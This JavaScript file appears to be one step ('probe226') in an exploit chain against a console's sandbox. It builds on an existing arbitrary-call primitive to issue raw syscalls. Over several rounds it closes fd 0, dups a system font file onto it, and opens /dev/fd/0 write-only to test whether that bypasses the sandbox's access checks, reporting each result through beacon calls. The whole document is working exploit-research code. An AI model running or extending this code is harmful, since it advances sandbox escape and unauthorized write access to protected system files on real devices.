// probe226 — static /dev/fd or dynamic fdescfs?  And a dup2-free way onto fd 0.
//
// probe225: dup2(font, 0) = -1 (sandbox protects fd 0).  probe224: getdents
// "/dev/fd" lists only 0,1,2, which real fdescfs would not do.
//
//   r0: randomized_path -> app dir
//   r1: open(font) -> ffd ; readlink("/dev/fd/0") -> target
//   r2: close(0) ; dup(ffd)   -> dup returns the lowest free fd (0 if free)
//   r3: lseek(0, SEEK_END) ; open("/dev/fd/0", O_RDONLY) -> ro
//   r4: lseek(ro, SEEK_END) ; open("/dev/fd/0", O_WRONLY) -> w
//   r5: beacon
//
// 0x154e8 from lseek(ro) means /dev/fd/0 follows the current fd 0 (dynamic).
// w >= 0 means the access-check bypass works.  Nothing is written.
const p226_SYS_OPEN = 5;
const p226_SYS_CLOSE = 6;
const p226_SYS_DUP = 41;
const p226_SYS_LSEEK = 478;
const p226_SYS_READLINK = 58;
const p226_SYS_RANDOMIZED_PATH = 602;

const p226_O_RDONLY = 0;
const p226_O_WRONLY = 1;

globalThis.POC_ROUNDS = 6;
globalThis.POC_QUIET = false;

let p226_pbuf = 0;
let p226_lenptr = 0;
let p226_rlbuf = 0;
let p226_name = '';
let p226_font_fd = -1;
let p226_new0 = -1;

function p226_prev(index) {
  const prev = globalThis.POC_PREV;
  if (!prev || prev[index] === null || prev[index] === undefined) return null;
  const signed = BigInt.asIntN(64, prev[index]);
  if (signed < 0n || signed > BigInt(Number.MAX_SAFE_INTEGER)) return -1;
  return Number(signed);
}

function p226_str(text) {
  const p = malloc(text.length + 1);
  for (let i = 0; i < text.length; i++) write8(p + i, text.charCodeAt(i) & 0xff);
  write8(p + text.length, 0);
  return p;
}

function p226_read_cstr(addr, max) {
  const base = native_context.stage.backing;
  let s = '';
  for (let i = 0; i < max; i++) {
    const c = stage_view.getUint8(addr - base + i);
    if (c === 0) break;
    s += String.fromCharCode(c);
  }
  return s;
}

function poc_prepare() {
  p226_pbuf = malloc(0x100);
  p226_lenptr = malloc(8);
  p226_rlbuf = malloc(0x100);
  for (let i = 0; i < 0x100; i++) {
    write8(p226_pbuf + i, 0);
    write8(p226_rlbuf + i, 0);
  }
  write64(p226_lenptr, 0x100);
  globalThis.PROBE_OUTPUTS = [];
}

function poc_run() {
  const T = native_context.targets;
  const round = globalThis.POC_ROUND;

  if (round === 0) {
    return [
      { rax: p226_SYS_RANDOMIZED_PATH, address: T.syscall_wrapper, args: [0, p226_pbuf, p226_lenptr], tag: 'rndpath' },
    ];
  }

  if (round === 1) {
    p226_name = p226_read_cstr(p226_pbuf, 0x40);
    const font = '/' + p226_name.replace(/^\/+/, '') + '/common/font/SST-Roman.otf';
    return [
      { rax: p226_SYS_OPEN, address: T.syscall_wrapper, args: [p226_str(font), p226_O_RDONLY, 0], tag: 'font' },
      { rax: p226_SYS_READLINK, address: T.syscall_wrapper, args: [p226_str('/dev/fd/0'), p226_rlbuf, 0x100], tag: 'readlink0' },
    ];
  }

  if (round === 2) {
    p226_font_fd = p226_prev(1);
    const rl = p226_prev(2);
    const target = p226_read_cstr(p226_rlbuf, 0x80);
    beacon('P226_RL', `name=${p226_name}|font=${p226_font_fd}|readlink0=${rl === null ? 'null' : rl}|target=${target}`);
    if (p226_font_fd === null || p226_font_fd < 0) return [];
    return [
      { rax: p226_SYS_CLOSE, address: T.syscall_wrapper, args: [0], tag: 'close0' },
      { rax: p226_SYS_DUP, address: T.syscall_wrapper, args: [p226_font_fd], tag: 'dup_font' },
    ];
  }

  if (round === 3) {
    const c = p226_prev(1);
    p226_new0 = p226_prev(2);
    beacon('P226_DUP', `close0=${c === null ? 'null' : c}|dup=${p226_new0 === null ? 'null' : p226_new0}`);
    return [
      { rax: p226_SYS_LSEEK, address: T.syscall_wrapper, args: [0, 0, 2], tag: 'size0' },
      { rax: p226_SYS_OPEN, address: T.syscall_wrapper, args: [p226_str('/dev/fd/0'), p226_O_RDONLY, 0], tag: 'devfd0_ro' },
    ];
  }

  if (round === 4) {
    const sz0 = p226_prev(1);
    const ro = p226_prev(2);
    beacon('P226_SIZE0', `size0=${sz0 === null ? 'null' : sz0}|ro=${ro === null ? 'null' : ro}`);
    return [
      { rax: p226_SYS_LSEEK, address: T.syscall_wrapper, args: [ro === null || ro < 0 ? 0 : ro, 0, 2], tag: 'size_ro' },
      { rax: p226_SYS_OPEN, address: T.syscall_wrapper, args: [p226_str('/dev/fd/0'), p226_O_WRONLY, 0], tag: 'devfd0_w' },
    ];
  }

  const szro = p226_prev(1);
  const w = p226_prev(2);
  beacon(
    'P226',
    `dup=${p226_new0}|ro_size=${szro === null ? 'null' : szro}|w=${w === null ? 'null' : w}` +
      `|0x154e8=dynamic,0=static`,
  );
  return [];
}

function poc_done() {
  return globalThis.POC_ROUND + 1 >= 6;
}

function poc_finish() {
  beacon('P226_END', 'done');
}
